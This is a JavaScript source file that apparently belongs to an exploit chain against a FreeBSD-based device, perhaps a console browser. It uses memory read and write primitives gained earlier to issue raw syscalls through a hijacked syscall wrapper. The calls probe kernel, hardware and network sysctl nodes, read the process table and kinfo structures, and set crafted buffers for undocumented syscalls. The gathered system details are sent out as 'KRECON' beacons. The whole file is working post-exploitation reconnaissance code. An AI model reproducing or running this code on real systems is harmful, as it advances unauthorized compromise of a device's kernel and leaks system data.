
const KRECON_KERNSUB = 32; // CTL_KERN second-level nodes mapped

const KRECON_REQUESTS = [];
const KRECON_METAS = [];

function krecon_ename(errno) {
  const names = { 1: 'EPERM', 2: 'ENOENT', 9: 'EBADF', 12: 'ENOMEM', 13: 'EACCES', 14: 'EFAULT', 22: 'EINVAL', 34: 'ERANGE', 78: 'ENOSYS' };
  return names[errno] || 'e' + errno;
}

function krecon_mib(values) {
  const mib = malloc(values.length * 4);
  for (let i = 0; i < values.length; i++) write32(mib + i * 4, values[i]);
  return mib;
}

function krecon_req(rax, args, meta, address) {
  const slot = KRECON_METAS.length;
  if (meta && meta.buf) write32(meta.buf + (meta.tagoff || 0), slot);
  if (meta && meta.size) write32(meta.size, slot);
  KRECON_REQUESTS.push({ rax: rax, address: address || native_context.targets.syscall_wrapper, args: args });
  KRECON_METAS.push(meta);
}

function krecon_probe(mib_values, name) {
  const mib = krecon_mib(mib_values);
  const size = malloc(8);
  krecon_req(SYSCALL.sysctl, [mib, mib_values.length, 0, size, 0, 0], { kind: 'probe', name: name, size: size });
}

function krecon_read(mib_values, buf_size, meta) {
  const mib = krecon_mib(mib_values);
  const buf = malloc(buf_size);
  const size = malloc(8);
  write64(size, buf_size);
  krecon_req(SYSCALL.sysctl, [mib, mib_values.length, buf, size, 0, 0], {
    kind: meta.kind,
    name: meta.name,
    buf: buf,
    len: buf_size,
  });
  return buf; // L0: callers reuse the allocation as probe scratch
}

function krecon_string_arg(text) {
  const bytes = new TextEncoder().encode(String(text));
  const buf = malloc(bytes.length + 1);
  const offset = buf - native_context.stage.backing;
  for (let i = 0; i < bytes.length; i++) stage_view.setUint8(offset + i, bytes[i]);
  stage_view.setUint8(offset + bytes.length, 0);
  return { buf: buf, len: bytes.length };
}

function krecon_build_requests() {
  KRECON_REQUESTS.length = 0;
  KRECON_METAS.length = 0;

  KRECON_METAS.push({ kind: 'val', name: 'pid' });
  KRECON_METAS.push({ kind: 'skip', name: 'notify' });

  krecon_req(SYSCALL.getuid, [], { kind: 'val', name: 'uid' });
  krecon_req(SYSCALL.is_in_sandbox, [], { kind: 'val', name: 'sandbox' });

  const fw_name = krecon_string_arg('kern.sdk_version');
  const fw_mib = malloc(8);
  const fw_xlen = malloc(8);
  write64(fw_xlen, 0x70);
  krecon_req(SYSCALL.sysctl, [0x300000000, 2, fw_mib, fw_xlen, fw_name.buf, fw_name.len], { kind: 'val', name: '' });
  const fw_buf = malloc(8);
  const fw_len = malloc(8);
  write64(fw_len, 8);
  krecon_req(SYSCALL.sysctl, [fw_mib, 2, fw_buf, fw_len, 0, 0], { kind: 'fw', name: 'fw', buf: fw_buf, len: 8 });

  krecon_read([1, 1], 0x80, { kind: 'text', name: 'ostype' });
  krecon_read([1, 2], 0x80, { kind: 'text', name: 'osrelease' });
  krecon_read([1, 4], 0x200, { kind: 'text', name: 'version' });
  krecon_read([1, 3], 8, { kind: 'u32', name: 'osrevision' });
  krecon_read([1, 21], 16, { kind: 'hex', name: 'boottime' });

  for (let k = 1; k <= KRECON_KERNSUB; k++) if (k === 1 || k === 2 || k === 3 || k === 4 || k === 10 || k === 20 || k === 21 || k === 24 || k === 22 || k === 23) krecon_probe([1, k], 'kern' + k);
  krecon_probe([99, 99], '');
  krecon_req(0, [], { kind: 'val', name: '' }, native_context.targets.errno_fn);

  for (let x = 0; x < 0; x++) krecon_probe([1, 14, x, 0], 'proc' + x);
  for (let h = 0; h <= 30; h++) if (h !== 5 && h !== 6) krecon_probe([6, h], 'hw' + h);
  for (let n = 0; n <= 40; n++) krecon_probe([4, n], 'net' + n);

  const procall_buf = krecon_read([1, 14, 0], 0x1000, { kind: 'hex', name: 'procall' });

  const kinfo_buf = krecon_read([1, 14, 1, 0], 0x600, { kind: 'hex', name: 'kinfo0' });

  const stat_a = procall_buf; // 0x814 @+0; procall line now shows its head
  const stat_b = kinfo_buf + 0x60; // ends +0x874; kinfo report stays clean
  const act_buf = kinfo_buf + 0x990; // sigaction in free arena (past L1 masks)
  write32(stat_a, 0x814);
  write32(stat_b, 0x814);
  write32(stat_b + 4, 0x6e72656b); // kern
  write32(stat_b + 8, 0x00006c65); // el
  write64(act_buf, 1); // SIG_IGN
  krecon_req(SYSCALL.sigaction, [12, act_buf, 0], { kind: 'val', name: '' });
  krecon_req(0x134, [1, stat_a, 0], { kind: 'hex', name: '', buf: stat_a + 0x400, len: 0x20 });
  krecon_req(0x134, [0, stat_b, 0], { kind: 'hex', name: '', buf: stat_b + 0x400, len: 0x20 });

  const mask_a = kinfo_buf + 0x880;
  const mask_b = kinfo_buf + 0x900;
  const rtp_buf = kinfo_buf + 0x980;
  krecon_req(SYSCALL.cpuset_getaffinity, [1, 2, -1, 0x80, mask_a], { kind: 'hex', name: '', buf: mask_a, len: 0x40 });
  krecon_req(SYSCALL.cpuset_getaffinity, [3, 3, -1, 0x80, mask_b], { kind: 'hex', name: '', buf: mask_b, len: 0x40 });
  krecon_req(SYSCALL.rtprio_thread, [0, 0, rtp_buf], { kind: 'hex', name: '', buf: rtp_buf, len: 0x10 });

  const pfd = kinfo_buf + 0x9b0; // pipe fd pair (8 bytes, free arena)
  krecon_req(SYSCALL.socket, [2, 2, 0], { kind: 'val', name: '' });
  krecon_req(SYSCALL.socket, [28, 2, 0], { kind: 'val', name: '' });
  const rnd = krecon_string_arg('/dev/random');
  krecon_req(SYSCALL.open, [rnd.buf, 0, 0], { kind: 'val', name: '' });
  const root = krecon_string_arg('/');
  krecon_req(SYSCALL.open, [root.buf, 0, 0], { kind: 'val', name: '' });
  krecon_req(SYSCALL.pipe, [pfd], { kind: 'hex', name: '', buf: pfd, len: 8 });
  krecon_req(0x16a, [], { kind: 'val', name: '' });

  return KRECON_REQUESTS;
}

function krecon_stage_hex(buf, length) {
  const offset = buf - native_context.stage.backing;
  let out = '';
  for (let i = 0; i < length; i++) {
    out += stage_view.getUint8(offset + i).toString(16).padStart(2, '0');
    if (i % 4 === 3) out += ' ';
  }
  return out.trimEnd();
}

function krecon_stage_string(buf, limit) {
  const offset = buf - native_context.stage.backing;
  let out = '';
  for (let i = 0; i < limit; i++) {
    const byte = stage_view.getUint8(offset + i);
    if (!byte) break;
    out += String.fromCharCode(byte);
  }
  return out;
}

function krecon_stage_u32(buf, plus) {
  return stage_view.getUint32(buf - native_context.stage.backing + (plus || 0), true);
}

function krecon_probe_size(slot) {
  const offset = slot - native_context.stage.backing;
  return BigInt(stage_view.getUint32(offset, true)) | (BigInt(stage_view.getUint32(offset + 4, true)) << 32n);
}

function krecon_result(index) {
  const low = stage_view.getUint32(RESULT_OFF + index * 8, true);
  const high = stage_view.getUint32(RESULT_OFF + index * 8 + 4, true);
  if (low === CHAIN_SENTINEL_LO && high === CHAIN_SENTINEL_HI) return null;
  return BigInt.asIntN(64, (BigInt(high) << 32n) | BigInt(low));
}

function recon_report() {
  flush_beacons(); // clear stale ring first (Boot 4 dropped 19)
  const group = [];
  let pid = 'unknown';

  const flush = () => {
    if (!group.length) return;
    beacon('KRECON-REPORT', group.join('|'));
    flush_beacons();
    group.length = 0;
  };

  for (let i = 0; i < KRECON_METAS.length; i++) {
    const meta = KRECON_METAS[i];
    const result = krecon_result(i);
    if (meta.kind === 'skip') continue;

    if (result === null) {
      group.push(meta.name + '=NOTEXEC');
      continue;
    }
    const signed = Number(result);
    const err = signed < 0 ? 'errno=' + -signed + '(' + krecon_ename(-signed) + ')' : null;
    const okval = '0x' + result.toString(16);

    if (meta.kind === 'val') {
      if (meta.name === 'pid') {
        pid = String(signed);
        group.push('pid=' + pid);
      } else {
        group.push(meta.name + '=' + (err || okval));
      }
      if (group.length >= 8) flush();
    } else if (meta.kind === 'probe') {
      if (signed < 0) group.push(meta.name + '=' + err);
      else {
        const size = Number(krecon_probe_size(meta.size));
        group.push(meta.name + '=ok' + (size ? ':sz' + size : ''));
      }
      if (group.length >= 10) flush();
    } else if (meta.kind === 'text') {
      group.push(meta.name + '=' + (err || krecon_stage_string(meta.buf, 240).slice(0, 240)));
      if (meta.name === 'version') flush();
      else if (group.length >= 4) flush();
    } else if (meta.kind === 'u32') {
      group.push(meta.name + '=' + (err || String(krecon_stage_u32(meta.buf, 0))));
    } else if (meta.kind === 'fw') {
      if (err) {
        group.push('fw=' + err);
      } else {
        const raw = krecon_stage_u32(meta.buf, 0);
        const bcd = (x) => (x >> 4) * 10 + (x & 0x0f);
        group.push('fw=' + bcd((raw >> 24) & 0xff) + '.' + String(bcd((raw >> 16) & 0xff)).padStart(2, '0'));
      }
    } else if (meta.kind === 'hex') {
      const length = Math.min(meta.len, meta.name === 'kinfo0' ? 96 : 64);
      group.push(meta.name + '=' + (err || krecon_stage_hex(meta.buf, length)));
      flush();
    }
  }
  flush();
  beacon('KRECON-DONE', 'requests=' + KRECON_METAS.length + '|pid=' + pid);
  flush_beacons();
}
//                                                                                                                                                                         